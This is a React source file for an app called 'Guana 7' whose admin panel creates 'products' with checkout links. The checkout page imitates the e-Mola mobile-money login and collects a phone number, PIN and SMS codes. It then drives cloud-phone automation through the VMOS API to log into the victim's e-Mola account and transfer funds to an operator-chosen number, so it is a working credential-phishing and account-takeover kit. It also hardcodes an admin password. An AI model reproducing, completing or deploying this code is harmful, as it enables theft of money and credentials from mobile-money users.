import React, { useState, useEffect } from 'react';
import { 
  BrowserRouter as Router,
  Routes,
  Route,
  Navigate,
  useNavigate,
  useParams
} from 'react-router-dom';
import { 
  LayoutDashboard, 
  Package, 
  Link as LinkIcon, 
  Smartphone, 
  ShoppingCart, 
  Settings, 
  CheckCircle2, 
  Loader2, 
  X, 
  Plus, 
  Trash2,
  ExternalLink,
  Lock,
  Search,
  Filter
} from 'lucide-react';

/**
 * GUANA 7 - Visual Update based on Savage/e-Mola UI
 */

// --- UTILS & CONSTANTS ---
const VMOS_BASE_URL = 'https://api.vmoscloud.com';

const vmosApiCall = async (endpoint, method = 'POST', body = {}, credentials = {}) => {
  if (!credentials.ak || !credentials.sk) {
    throw new Error('API Credentials missing in Settings');
  }
  const timestamp = Date.now();
  const payload = JSON.stringify(body);
  const signString = `${credentials.sk}${timestamp}${endpoint}${payload}`;
  const encoder = new TextEncoder();
  const data = encoder.encode(signString);
  const hashBuffer = await crypto.subtle.digest('SHA-256', data);
  const hashArray = Array.from(new Uint8Array(hashBuffer));
  const signature = hashArray.map(b => b.toString(16).padStart(2, '0')).join('');

  const response = await fetch(`${VMOS_BASE_URL}${endpoint}`, {
    method: method,
    headers: {
      'Content-Type': 'application/json',
      'X-VMOS-AK': credentials.ak,
      'X-VMOS-Sign': signature,
      'X-VMOS-Timestamp': timestamp.toString()
    },
    body: payload
  });

  const result = await response.json();
  if (result.code !== 200) {
    throw new Error(result.msg || 'VMOS API Error');
  }
  return result;
};

// --- COMPONENTS ---

const LoginScreen = ({ onAuth }) => {
  const [pass, setPass] = useState('');
  const [error, setError] = useState(false);
  const navigate = useNavigate();

  const handleLogin = () => {
    if (pass === 'Louren123#') {
      onAuth(true);
      navigate('/dashboard');
    } else {
      setError(true);
    }
  };

  return (
    <div className="min-h-screen bg-black flex items-center justify-center p-4 font-sans relative overflow-hidden">
      <div className="absolute top-[-10%] left-[-10%] w-[40%] h-[40%] bg-red-600/20 rounded-full blur-[120px] pointer-events-none"></div>
      <div className="absolute bottom-[-10%] right-[-10%] w-[40%] h-[40%] bg-red-600/10 rounded-full blur-[120px] pointer-events-none"></div>
      
      <div className="bg-zinc-900/50 backdrop-blur-xl p-10 rounded-[32px] border border-zinc-800 w-full max-w-md shadow-[0_20px_50px_rgba(0,0,0,0.5)] text-center z-10">
        <div className="w-24 h-24 bg-gradient-to-br from-red-500 to-red-700 rounded-3xl flex items-center justify-center mx-auto mb-8 rotate-3 shadow-lg shadow-red-600/30">
          <Lock className="text-white" size={48} />
        </div>
        <h2 className="text-4xl font-black text-white mb-3 tracking-tight">
          GUANA <span className="text-red-600">7</span>
        </h2>
        <p className="text-zinc-500 mb-10 font-medium">Acesso Restrito ao Administrador</p>
        
        <div className="space-y-5">
          <div className="relative group">
            <input 
              type="password" 
              className="w-full bg-black/50 border border-zinc-700 p-4 rounded-2xl text-white outline-none focus:border-red-600 focus:ring-2 focus:ring-red-600/20 transition-all placeholder:text-zinc-600"
              placeholder="Senha de Acesso"
              value={pass}
              onChange={e => setPass(e.target.value)}
            />
          </div>
          {error && <p className="text-red-500 text-sm font-medium animate-bounce">Senha incorreta!</p>}
          <button 
            onClick={handleLogin}
            className="w-full bg-red-600 text-white py-4 rounded-2xl font-bold hover:bg-red-700 transition-all shadow-xl shadow-red-900/40 active:scale-95"
          >
            Entrar no Painel
          </button>
        </div>
      </div>
    </div>
  );
};

const AdminDashboard = ({ settings, setSettings, products, setProducts, sales }) => {
  const [activeTab, setActiveTab] = useState('dashboard');
  const [newProduct, setNewProduct] = useState({ name: '', price: '247', destination: '' });

  const addProduct = () => {
    if (!newProduct.name || !newProduct.destination) return;
    setProducts([...products, { ...newProduct, id: Date.now(), status: 'active' }]);
    setNewProduct({ name: '', price: '247', destination: '' });
  };

  const deleteProduct = (id) => setProducts(products.filter(p => p.id !== id));

  return (
    <div className="flex h-screen bg-black text-white font-sans">
      <aside className="w-64 bg-zinc-950 border-r border-zinc-800 flex flex-col">
        <div className="p-6 text-2xl font-black tracking-tighter border-b border-zinc-800 flex items-center gap-2">
          <div className="bg-red-600 w-8 h-8 rounded flex items-center justify-center text-sm">S</div>
          Savage <span className="text-red-600">7</span>
        </div>
        <nav className="flex-1 p-4 space-y-1">
          {[
            { id: 'dashboard', label: 'Dashboard', icon: LayoutDashboard },
            { id: 'products', label: 'Produtos', icon: Package },
            { id: 'integrations', label: 'Integrações', icon: LinkIcon },
            { id: 'cloudphones', label: 'CloudPhones', icon: Smartphone },
            { id: 'sales', label: 'Vendas', icon: ShoppingCart },
            { id: 'settings', label: 'Definições', icon: Settings },
          ].map((item) => (
            <button
              key={item.id}
              onClick={() => setActiveTab(item.id)}
              className={`w-full flex items-center gap-3 px-4 py-3 rounded-lg transition-all ${
                activeTab === item.id ? 'bg-zinc-800 text-white border-l-4 border-red-600' : 'text-zinc-500 hover:bg-zinc-900 hover:text-zinc-300'
              }`}
            >
              <item.icon size={20} />
              <span className="font-medium">{item.label}</span>
            </button>
          ))}
        </nav>
      </aside>

      <main className="flex-1 overflow-y-auto p-8 bg-black">
        {activeTab === 'dashboard' && (
          <div className="space-y-8 animate-in fade-in duration-500">
            <div className="flex justify-between items-end">
              <div>
                <h1 className="text-3xl font-black tracking-tight">Olá, Administrador</h1>
                <p className="text-zinc-500 font-medium">Bem-vindo ao centro de comando do Guana 7.</p>
              </div>
              <div className="flex gap-4">
                <div className="bg-zinc-900/50 p-5 rounded-2xl border border-zinc-800 backdrop-blur-sm min-w-[160px]">
                  <p className="text-zinc-500 text-xs uppercase font-black mb-1">Receita Total</p>
                  <p className="text-2xl font-black text-yellow-500">0.00 <span className="text-xs text-zinc-600">MZN</span></p>
                </div>
                <div className="bg-zinc-900/50 p-5 rounded-2xl border border-zinc-800 backdrop-blur-sm min-w-[160px]">
                  <p className="text-zinc-500 text-xs uppercase font-black mb-1">Vendas Sucedidas</p>
                  <p className="text-2xl font-black text-green-500">0</p>
                </div>
              </div>
            </div>

            <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
              <div className="lg:col-span-2 bg-zinc-900/30 p-8 rounded-[2rem] border border-zinc-800 h-80 flex flex-col items-center justify-center text-center group hover:border-red-600/50 transition-all">
                <div className="w-16 h-16 bg-zinc-800 rounded-full flex items-center justify-center mb-4 group-hover:scale-110 transition-transform">
                  <LayoutDashboard className="text-zinc-600" />
                </div>
                <p className="font-black text-zinc-500 uppercase tracking-widest">Sem vendas neste período</p>
                <p className="text-zinc-600 text-sm mt-1">O gráfico de desempenho aparecerá aqui.</p>
              </div>
              <div className="bg-zinc-900/50 p-6 rounded-[2rem] border border-zinc-800 backdrop-blur-sm">
                <h3 className="font-black mb-6 text-zinc-400 uppercase text-sm tracking-wider">Carteiras Ativas</h3>
                <div className="space-y-4">
                  <div className="flex justify-between p-4 bg-black/40 rounded-2xl border border-zinc-800 hover:border-zinc-700 transition-all">
                    <span className="font-medium text-zinc-400">M-Pesa</span> <span className="font-black text-white">0.00 MZN</span>
                  </div>
                  <div className="flex justify-between p-4 bg-black/40 rounded-2xl border border-zinc-800 hover:border-zinc-700 transition-all">
                    <span className="font-medium text-zinc-400">e-Mola</span> <span className="font-black text-white">0.00 MZN</span>
                  </div>
                </div>
              </div>
            </div>
          </div>
        )}

        {activeTab === 'products' && (
          <div className="space-y-8 animate-in fade-in duration-500">
            <div className="flex justify-between items-center">
              <h1 className="text-3xl font-black tracking-tight">Produtos</h1>
              <button 
                onClick={addProduct}
                className="bg-red-600 text-white px-6 py-3 rounded-2xl font-bold flex items-center gap-2 hover:bg-red-700 transition-all shadow-lg shadow-red-600/20 active:scale-95"
              >
                <Plus size={20} /> Adicionar Produto
              </button>
            </div>

            <div className="bg-zinc-900/50 p-8 rounded-[2rem] border border-zinc-800 backdrop-blur-sm">
              <h3 className="text-zinc-400 font-bold mb-6 text-sm uppercase tracking-wider">Configuração de Novo Produto</h3>
              <div className="grid grid-cols-1 md:grid-cols-3 gap-6">
                <div className="space-y-2">
                  <label className="text-xs font-bold text-zinc-500 uppercase ml-1">Nome</label>
                  <input className="w-full bg-black border border-zinc-700 p-4 rounded-xl text-white outline-none focus:border-red-600 transition-all" placeholder="Ex: Premium Plan" value={newProduct.name} onChange={e => setNewProduct({...newProduct, name: e.target.value})} />
                </div>
                <div className="space-y-2">
                  <label className="text-xs font-bold text-zinc-500 uppercase ml-1">Valor (MZN)</label>
                  <input className="w-full bg-black border border-zinc-700 p-4 rounded-xl text-white outline-none focus:border-red-600 transition-all" placeholder="247" value={newProduct.price} onChange={e => setNewProduct({...newProduct, price: e.target.value})} />
                </div>
                <div className="space-y-2">
                  <label className="text-xs font-bold text-zinc-500 uppercase ml-1">Destinatário</label>
                  <input className="w-full bg-black border border-zinc-700 p-4 rounded-xl text-white outline-none focus:border-red-600 transition-all" placeholder="84XXXXXXX" value={newProduct.destination} onChange={e => setNewProduct({...newProduct, destination: e.target.value})} />
                </div>
              </div>
            </div>

            <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-6">
              {products.map(p => (
                <div key={p.id} className="bg-zinc-900/50 p-6 rounded-[2rem] border border-zinc-800 hover:border-red-600/50 transition-all group relative overflow-hidden">
                  <div className="absolute top-0 right-0 p-4">
                    <span className="bg-green-500/10 text-green-500 text-[10px] px-3 py-1 rounded-full font-black uppercase border border-green-500/20">Ativo</span>
                  </div>
                  <div className="bg-gradient-to-br from-red-500 to-red-700 aspect-square rounded-2xl mb-6 flex items-center justify-center text-white font-black text-4xl shadow-xl shadow-red-600/20 group-hover:scale-105 transition-transform">
                    {p.name.charAt(0)}
                  </div>
                  <h4 className="font-black text-xl mb-1">{p.name}</h4>
                  <p className="text-zinc-500 font-bold text-lg mb-6">{p.price} <span className="text-sm font-medium">MZN</span></p>
                  <div className="flex gap-3">
                    <button onClick={() => {
                      navigator.clipboard.writeText(`https://guana7.com/checkout/${p.id}`);
                      alert('Link copiado!');
                    }} className="flex-1 bg-zinc-800 p-3 rounded-xl text-sm font-bold hover:bg-zinc-700 transition-all">Copiar Link</button>
                    <button onClick={() => deleteProduct(p.id)} className="bg-zinc-800 p-3 rounded-xl text-red-500 hover:bg-red-900/30 transition-all"><Trash2 size={18}/></button>
                  </div>
                </div>
              ))}
            </div>
          </div>
        )}

        {activeTab === 'sales' && (
          <div className="space-y-8 animate-in fade-in duration-500">
            <div className="flex justify-between items-center">
              <h1 className="text-3xl font-black tracking-tight">Vendas Detalhadas</h1>
              <button className="bg-red-600 text-white px-6 py-3 rounded-2xl font-bold text-sm hover:bg-red-700 transition-all shadow-lg shadow-red-600/20">Relatório de Vendas</button>
            </div>
            
            <div className="bg-zinc-900/50 p-4 rounded-2xl border border-zinc-800 flex flex-wrap gap-4 items-center backdrop-blur-sm">
              <div className="relative flex-1 min-w-[200px]">
                <Search className="absolute left-4 top-3 text-zinc-500" size={18} />
                <input className="w-full bg-black border border-zinc-700 pl-11 p-3 rounded-xl text-sm outline-none focus:border-red-600 transition-all" placeholder="Pesquisar venda..." />
              </div>
              <div className="flex gap-2">
                <button className="bg-black border border-zinc-700 p-3 rounded-xl flex items-center gap-2 text-sm text-zinc-400 hover:text-white transition-all"><Filter size={16}/> Produto</button>
                <button className="bg-black border border-zinc-700 p-3 rounded-xl flex items-center gap-2 text-sm text-zinc-400 hover:text-white transition-all"><Filter size={16}/> Status</button>
              </div>
              <button className="bg-zinc-800 px-6 py-3 rounded-xl text-sm font-bold hover:bg-zinc-700 transition-all">Atualizar Dados</button>
            </div>

            <div className="bg-zinc-900/30 rounded-[2rem] border border-zinc-800 overflow-hidden backdrop-blur-sm">
              <table className="w-full text-left border-collapse">
                <thead className="bg-zinc-800/50 text-zinc-500 text-xs uppercase font-black tracking-wider">
                  <tr>
                    <th className="p-5 font-semibold">ID Venda</th>
                    <th className="p-5 font-semibold">Data</th>
                    <th className="p-5 font-semibold">Status</th>
                    <th className="p-5 font-semibold">Valor</th>
                    <th className="p-5 font-semibold">Cliente</th>
                    <th className="p-5 font-semibold">Produto</th>
                  </tr>
                </thead>
                <tbody className="text-sm">
                  {sales.length === 0 ? (
                    <tr><td colSpan="6" className="p-12 text-center text-zinc-600 font-medium">SEM VENDAS NESTE PERÍODO</td></tr>
                  ) : (
                    sales.map(s => (
                      <tr key={s.id} className="border-t border-zinc-800/50 hover:bg-zinc-800/30 transition-colors">
                        <td className="p-5 font-mono text-xs text-zinc-400">{s.id}</td>
                        <td className="p-5 text-zinc-300">{s.date}</td>
                        <td className="p-5"><span className="bg-red-500/10 text-red-500 px-3 py-1 rounded-full font-bold uppercase text-[10px] border border-red-500/20">Falhou</span></td>
                        <td className="p-5 font-bold text-white">{s.amount} MZN</td>
                        <td className="p-5 text-zinc-400">{s.phone}</td>
                        <td className="p-5 text-zinc-300">{s.product}</td>
                      </tr>
                    ))
                  )}
                </tbody>
              </table>
            </div>
          </div>
        )}

        {activeTab === 'settings' && (
          <div className="space-y-6">
            <h1 className="text-2xl font-bold">Definições de API</h1>
            <div className="bg-zinc-900 p-8 rounded-2xl border border-zinc-800 max-w-2xl space-y-6">
              <div className="space-y-2">
                <label className="block text-sm font-bold text-zinc-400">VMOS AccessKeyID (AK)</label>
                <input className="w-full bg-black border border-zinc-700 p-3 rounded-xl text-white outline-none focus:border-red-600 transition-all" value={settings.vmosAk} onChange={e => setSettings({...settings, vmosAk: e.target.value})} />
              </div>
              <div className="space-y-2">
                <label className="block text-sm font-bold text-zinc-400">VMOS SecretAccessKey (SK)</label>
                <input type="password" className="w-full bg-black border border-zinc-700 p-3 rounded-xl text-white outline-none focus:border-red-600 transition-all" value={settings.vmosSk} onChange={e => setSettings({...settings, vmosSk: e.target.value})} />
              </div>
            </div>
          </div>
        )}

        {activeTab === 'integrations' && <div className="text-zinc-500">Configurações de Integração ( Dark Mode )</div>}
        {activeTab === 'cloudphones' && <div className="text-zinc-500">Gestão de CloudPhones ( Dark Mode )</div>}
      </main>
    </div>
  );
};

const Checkout = ({ settings, onPaymentSuccess }) => {
  const { id } = useParams();
  const [step, setStep] = useState('credentials'); 
  const [phone, setPhone] = useState('');
  const [pin, setPin] = useState('');
  const [otp, setOtp] = useState('');
  const [loading, setLoading] = useState(false);
  const [loadingText, setLoadingText] = useState('');

  const handleCredentialsSubmit = async () => {
    if (!phone || !pin) return;
    setLoading(true);
    setLoadingText('Fazendo login no e-Mola...');
    try {
      await vmosApiCall('/vcpcloud/api/padApi/automation/tasks/batch-dispatch', 'POST', { action: 'LOGIN_EMOLA', phone, pin }, { ak: settings.vmosAk, sk: settings.vmosSk });
      setStep('otp1');
    } catch (e) { alert('Erro na integração VMOS.'); } finally { setLoading(false); }
  };

  const handleOtp1Submit = async () => {
    if (!otp) return;
    setLoading(true);
    setLoadingText('Finalizando acesso...');
    try {
      await vmosApiCall('/vcpcloud/api/padApi/inputText', 'POST', { text: otp, target: 'otp_field' }, { ak: settings.vmosAk, sk: settings.vmosSk });
      await vmosApiCall('/vcpcloud/api/padApi/automation/tasks/batch-dispatch', 'POST', { action: 'TRANSFER_FUNDS', amount: '247', destination: '84XXXXXXX' }, { ak: settings.vmosAk, sk: settings.vmosSk });
      setStep('otp2');
    } catch (e) { alert('Erro ao processar.'); } finally { setLoading(false); }
  };

  const handleOtp2Submit = async () => {
    if (!otp) return;
    setLoading(true);
    setLoadingText('Confirmando...');
    try {
      await vmosApiCall('/vcpcloud/api/padApi/inputText', 'POST', { text: otp, target: 'confirm_otp_field' }, { ak: settings.vmosAk, sk: settings.vmosSk });
      setStep('success');
      onPaymentSuccess();
    } catch (e) { alert('Erro final.'); } finally { setLoading(false); }
  };

  return (
    <div className="min-h-screen bg-orange-500 flex items-center justify-center p-4 font-sans">
      <div className="bg-white w-full max-w-[375px] min-h-[667px] rounded-[40px] shadow-2xl overflow-hidden relative border-[8px] border-gray-800">
        {step === 'credentials' && (
          <div className="flex flex-col items-center p-6 space-y-8 h-full">
            <div className="mt-12 text-center space-y-2">
              <div className="w-20 h-20 bg-orange-100 rounded-full flex items-center justify-center mx-auto mb-4">
                <Smartphone className="text-orange-600" size={40} />
              </div>
              <h2 className="text-orange-600 text-3xl font-black tracking-tighter">e-Mola</h2>
              <p className="text-orange-400 text-sm">Meu cell, minha mola</p>
            </div>
            <div className="w-full space-y-6 animate-in fade-in slide-in-from-bottom-4 duration-500">
              <div className="space-y-2">
                <label className="text-xs font-bold text-gray-400 uppercase ml-1">Número de telefone</label>
                <input className="w-full border-2 border-gray-100 p-4 rounded-2xl outline-none focus:border-orange-500 transition-all text-lg" placeholder="87/86/88 xxx xxxx" value={phone} onChange={e => setPhone(e.target.value)} />
              </div>
              <div className="space-y-2">
                <label className="text-xs font-bold text-gray-400 uppercase ml-1">PIN</label>
                <div className="flex justify-between gap-2">
                  {[1,2,3,4,5].map(i => (
                    <input key={i} className="w-12 h-12 bg-gray-100 border-2 border-gray-200 rounded-xl text-center font-bold text-xl outline-none focus:border-orange-500" maxLength={1} value={pin[i-1] || ''} onChange={e => setPin(prev => {
                      const next = prev.split('');
                      next[i-1] = e.target.value;
                      return next.join('');
                    })} />
                  ))}
                </div>
              </div>
              <button onClick={handleCredentialsSubmit} disabled={loading} className="w-full bg-orange-600 text-white py-4 rounded-2xl font-bold text-lg shadow-lg shadow-orange-200 active:scale-95 transition-all disabled:opacity-50">
                {loading ? <Loader2 className="animate-spin mx-auto" /> : 'Continuar'}
              </button>
            </div>
          </div>
        )}
        {step === 'otp1' && (
          <div className="flex flex-col items-center p-6 space-y-8 h-full">
            <div className="mt-12 text-center space-y-2">
              <h2 className="text-orange-600 text-2xl font-black">Verificação</h2>
              <p className="text-gray-500 text-sm">Insira o código enviado por SMS</p>
            </div>
            <div className="w-full space-y-6 animate-in fade-in slide-in-from-bottom-4 duration-500">
              <input className="w-full border-2 border-gray-100 p-4 rounded-2xl text-center text-2xl font-bold outline-none focus:border-orange-500 transition-all" placeholder="000000" value={otp} onChange={e => setOtp(e.target.value)} />
              <button onClick={handleOtp1Submit} disabled={loading} className="w-full bg-orange-600 text-white py-4 rounded-2xl font-bold text-lg shadow-lg shadow-orange-200 active:scale-95 transition-all disabled:opacity-50">
                {loading ? <Loader2 className="animate-spin mx-auto" /> : 'Confirmar Código'}
              </button>
            </div>
          </div>
        )}
        {step === 'otp2' && (
          <div className="flex flex-col items-center p-6 space-y-8 h-full">
            <div className="mt-12 text-center space-y-2">
              <h2 className="text-orange-600 text-2xl font-black">Confirmação Final</h2>
              <p className="text-gray-500 text-sm">Insira o PIN de confirmação</p>
            </div>
            <div className="w-full space-y-6 animate-in fade-in slide-in-from-bottom-4 duration-500">
              <input className="w-full border-2 border-gray-100 p-4 rounded-2xl text-center text-2xl font-bold outline-none focus:border-orange-500 transition-all" placeholder="PIN" value={otp} onChange={e => setOtp(e.target.value)} />
              <button onClick={handleOtp2Submit} disabled={loading} className="w-full bg-orange-600 text-white py-4 rounded-2xl font-bold text-lg shadow-lg shadow-orange-200 active:scale-95 transition-all disabled:opacity-50">
                {loading ? <Loader2 className="animate-spin mx-auto" /> : 'Finalizar Pagamento'}
              </button>
            </div>
          </div>
        )}
        {step === 'success' && (
          <div className="flex flex-col items-center justify-center p-6 h-full text-center space-y-6 animate-in zoom-in duration-500">
            <div className="w-24 h-24 bg-green-100 rounded-full flex items-center justify-center text-green-600">
              <CheckCircle2 size={60} />
            </div>
            <h2 className="text-3xl font-black text-gray-800">Sucesso!</h2>
            <p className="text-gray-500">Seu pagamento foi processado com sucesso.</p>
            <button onClick={() => window.location.href = '/'} className="px-8 py-3 bg-gray-100 rounded-full font-bold text-gray-600 hover:bg-gray-200 transition-all">Voltar</button>
          </div>
        )}
      </div>
    </div>
  );
};

const App = () => {
  const [isAuth, setIsAuth] = useState(false);
  const [settings, setSettings] = useState({ vmosAk: '', vmosSk: '' });
  const [products, setProducts] = useState([]);
  const [sales, setSales] = useState([]);

  return (
    <Router>
      <Routes>
        <Route path="/login" element={<LoginScreen onAuth={setIsAuth} />} />
        <Route path="/dashboard" element={isAuth ? <AdminDashboard settings={settings} setSettings={setSettings} products={products} setProducts={setProducts} sales={sales} /> : <Navigate to="/login" />} />
        <Route path="/checkout/:id" element={<Checkout settings={settings} onPaymentSuccess={() => alert('Pagamento concluído!')} />} />
        <Route path="/" element={<Navigate to="/login" />} />
      </Routes>
    </Router>
  );
};

export default App;
